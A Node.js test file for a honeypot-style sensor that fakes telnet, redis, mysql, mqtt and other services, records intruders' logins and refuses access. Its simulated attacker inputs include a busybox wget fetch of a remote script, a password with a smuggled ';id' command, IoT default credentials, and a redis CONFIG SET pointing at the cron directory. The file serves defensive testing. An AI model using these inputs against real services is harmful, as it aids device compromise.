import test from 'node:test';
import assert from 'node:assert/strict';
import net from 'node:net';
import { createSensor } from '../sensor/sensor.mjs';
import { SSH_BANNER, MYSQL_GREETING, parseMqttConnect } from '../sensor/sessions.mjs';
import { LIMITS } from '../lib/config.mjs';
import { checkEvent } from '../lib/frame.mjs';

const limits = { ...LIMITS, idleMs: 300, sessionMs: { lan: 2000, wan: 2000 } };

// Starts one service on a free port, runs `talk`, returns [reply text, event].
async function session(role, svc, talk) {
  const events = [];
  const spec = [{ port: 0, svc }];
  const s = await createSensor({ lan: role === 'lan' ? spec : [], wan: role === 'wan' ? spec : [], limits, emit: (e) => events.push(e), host: '127.0.0.1' });
  const sock = net.connect(s.ports[0], '127.0.0.1');
  let reply = '';
  sock.on('data', (d) => { reply += d.toString('latin1'); });
  const closed = new Promise((r) => sock.on('close', r));
  await new Promise((r) => sock.on('connect', r));
  await talk(sock, () => reply);
  await closed;
  for (let i = 0; i < 50 && !events.length; i++) await new Promise((r) => setTimeout(r, 10));
  await s.close();
  assert.equal(events.length, 1);
  assert.equal(checkEvent(events[0]), null, 'event passes the collector schema');
  return [reply, events[0]];
}

const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const until = async (get, text) => { for (let i = 0; i < 100 && !get().includes(text); i++) await wait(10); };

test('telnet trap records logins, never lets anyone in, never echoes', async () => {
  const [reply, ev] = await session('wan', 'telnet', async (sock, got) => {
    for (const [u, p] of [['root', 'xc3511'], ['admin', 'admin'], ['support', 's3cr3t;id']]) {
      await until(got, 'login: ');
      sock.write(Buffer.from([255, 253, 1]));
      sock.write(u + '\r\n');
      await until(got, 'Password: ');
      sock.write(p + '\r\n');
      await until(got, 'incorrect');
    }
    sock.write('/bin/busybox wget http://x/y.sh\r\n');
  });
  assert.deepEqual(ev.creds, [{ u: 'root', p: 'xc3511' }, { u: 'admin', p: 'admin' }, { u: 'support', p: 's3cr3t;id' }]);
  assert.equal(ev.role, 'wan');
  for (const secret of ['xc3511', 's3cr3t', 'busybox']) assert.ok(!reply.includes(secret), 'reply never contains client text');
  assert.ok(!/\$ |# |Welcome|Last login/.test(reply), 'no shell prompt');
});

test('ssh trap sends a banner, records the client id, then closes', async () => {
  const [reply, ev] = await session('wan', 'ssh', async (sock, got) => {
    await until(got, 'SSH-2.0');
    sock.write('SSH-2.0-Go\r\n');
  });
  assert.equal(reply, SSH_BANNER);
  assert.equal(ev.ident, 'SSH-2.0-Go');
});

test('ftp tripwire records USER/PASS and refuses', async () => {
  const [reply, ev] = await session('lan', 'ftp', async (sock, got) => {
    await until(got, '220');
    sock.write('USER anonymous\r\n');
    await until(got, '331');
    sock.write('PASS guest@\r\n');
    await until(got, '530');
    sock.write('QUIT\r\n');
  });
  assert.deepEqual(ev.creds, [{ u: 'anonymous', p: 'guest@' }]);
  assert.ok(!reply.includes('guest@'));
  assert.equal(ev.role, 'lan');
});

test('http tripwire answers 401 and decodes basic auth', async () => {
  const [reply, ev] = await session('lan', 'http', async (sock) => {
    sock.write('GET / HTTP/1.1\r\nHost: x\r\nAuthorization: Basic ' + Buffer.from('admin:1234').toString('base64') + '\r\n\r\n');
  });
  assert.match(reply, /^HTTP\/1\.1 401/);
  assert.deepEqual(ev.creds, [{ u: 'admin', p: '1234' }]);
  assert.match(ev.data, /^GET \/ HTTP\/1\.1\\x0d\\x0aHost/);
});

test('smb tripwire records raw bytes as escaped text and closes when idle', async () => {
  const [reply, ev] = await session('lan', 'smb', async (sock) => {
    sock.write(Buffer.from([0x00, 0x00, 0x00, 0x2f, 0xff, 0x53, 0x4d, 0x42]));
  });
  assert.equal(reply, '');
  assert.equal(ev.data, '\\x00\\x00\\x00/\\xffSMB');
  assert.equal(ev.n, 8);
});

test('http tripwire records the user name from digest auth', async () => {
  const [, ev] = await session('lan', 'http', async (sock) => {
    sock.write('GET / HTTP/1.1\r\nAuthorization: Digest username="admin", realm="x", nonce="1", uri="/", response="ab"\r\n\r\n');
  });
  assert.deepEqual(ev.creds, [{ u: 'admin', p: '(digest)' }]);
});

test('rtsp (camera) tripwire answers 401 and records basic auth', async () => {
  const [reply, ev] = await session('lan', 'rtsp', async (sock) => {
    sock.write('DESCRIBE rtsp://192.168.1.13/stream1 RTSP/1.0\r\nCSeq: 7\r\nAuthorization: Basic ' + Buffer.from('admin:12345').toString('base64') + '\r\n\r\n');
  });
  assert.match(reply, /^RTSP\/1\.0 401 Unauthorized\r\n/);
  assert.ok(!reply.includes('stream1') && !reply.includes('CSeq: 7'), 'nothing echoed');
  assert.deepEqual(ev.creds, [{ u: 'admin', p: '12345' }]);
});

test('redis tripwire refuses everything and records AUTH, inline and RESP', async () => {
  const [reply, ev] = await session('lan', 'redis', async (sock, got) => {
    sock.write('AUTH hunter2\r\n');
    await until(got, 'WRONGPASS');
    sock.write('*3\r\n$4\r\nAUTH\r\n$5\r\nadmin\r\n$6\r\nsecret\r\n');
    await until(got, 'WRONGPASS invalid username-password pair or user is disabled.\r\n-WRONGPASS');
    sock.write('CONFIG SET dir /var/spool/cron\r\n');
    await until(got, 'NOAUTH');
    sock.write('QUIT\r\n');
  });
  assert.deepEqual(ev.creds, [{ u: 'default', p: 'hunter2' }, { u: 'admin', p: 'secret' }]);
  for (const s of ['hunter2', 'secret', 'cron']) assert.ok(!reply.includes(s), 'reply never contains client text');
  assert.ok(reply.endsWith('+OK\r\n'));
});

test('mysql tripwire greets, records the user name, refuses with a fixed error', async () => {
  const [reply, ev] = await session('lan', 'mysql', async (sock, got) => {
    await until(got, 'mysql_native_password');
    const body = Buffer.concat([Buffer.from([0x85, 0xa6, 0x0f, 0]), Buffer.from([0, 0, 0, 1]), Buffer.from([0x21]), Buffer.alloc(23),
      Buffer.from('root\0'), Buffer.from([20]), Buffer.alloc(20, 0x41)]);
    const head = Buffer.from([body.length, 0, 0, 1]);
    sock.write(Buffer.concat([head, body]));
  });
  assert.ok(reply.startsWith(MYSQL_GREETING.toString('latin1')));
  assert.ok(reply.endsWith('#28000Access denied'));
  assert.ok(!reply.slice(MYSQL_GREETING.length).includes('root'), 'error never names the user');
  assert.equal(ev.ident, 'user root');
});

const mqttConnect = (id, user, pass, level = 4) => {
  const s = (t) => { const b = Buffer.from(t); return Buffer.concat([Buffer.from([b.length >> 8, b.length & 255]), b]); };
  const flags = (user ? 0x80 : 0) | (pass ? 0x40 : 0) | 0x02;
  const props = level === 5 ? Buffer.from([0]) : Buffer.alloc(0);
  const body = Buffer.concat([s('MQTT'), Buffer.from([level, flags, 0, 60]), props, s(id), user ? s(user) : Buffer.alloc(0), pass ? s(pass) : Buffer.alloc(0)]);
  return Buffer.concat([Buffer.from([0x10, body.length]), body]);
};

test('mqtt tripwire records client id and login, answers "not authorized"', async () => {
  const [reply, ev] = await session('lan', 'mqtt', async (sock) => { sock.write(mqttConnect('sensor-1', 'admin', 'hunter2')); });
  assert.deepEqual(Buffer.from(reply, 'latin1'), Buffer.from([0x20, 0x02, 0x00, 0x05]));
  assert.equal(ev.ident, 'client sensor-1');
  assert.deepEqual(ev.creds, [{ u: 'admin', p: 'hunter2' }]);
});

test('mqtt CONNECT parsing is bounded and never throws', () => {
  const ok = mqttConnect('x', 'u', 'p');
  assert.equal(parseMqttConnect(ok.subarray(0, 5)), null, 'waits for the rest');
  assert.deepEqual(parseMqttConnect(Buffer.from([0x30, 0x00])), { bad: true }, 'not a CONNECT');
  const lying = Buffer.from(ok); lying[ok.length - 3] = 0x7f; // password length points past the end
  assert.deepEqual(parseMqttConnect(lying), { bad: true });
  assert.deepEqual(parseMqttConnect(Buffer.from([0x10, 0xff, 0xff, 0xff, 0xff, 0x7f])), { bad: true }, 'length over 4 bytes');
  const v5 = parseMqttConnect(mqttConnect('cam', null, null, 5));
  assert.equal(v5.level, 5);
  assert.equal(String(v5.id), 'cam');
  for (let i = 0; i < 300; i++) {
    const junk = Buffer.from(Array.from({ length: 2 + (i % 40) }, (_, j) => (i * 31 + j * 17) & 255));
    junk[0] = 0x10;
    parseMqttConnect(junk); // must not throw
  }
});

test('a client sending too much is cut off', async () => {
  const [, ev] = await session('lan', 'smb', async (sock) => {
    sock.write(Buffer.alloc(LIMITS.maxInBytes + 10, 0x41));
  });
  assert.ok(ev.n > LIMITS.maxInBytes);
  assert.equal(ev.data.length, LIMITS.data);
});
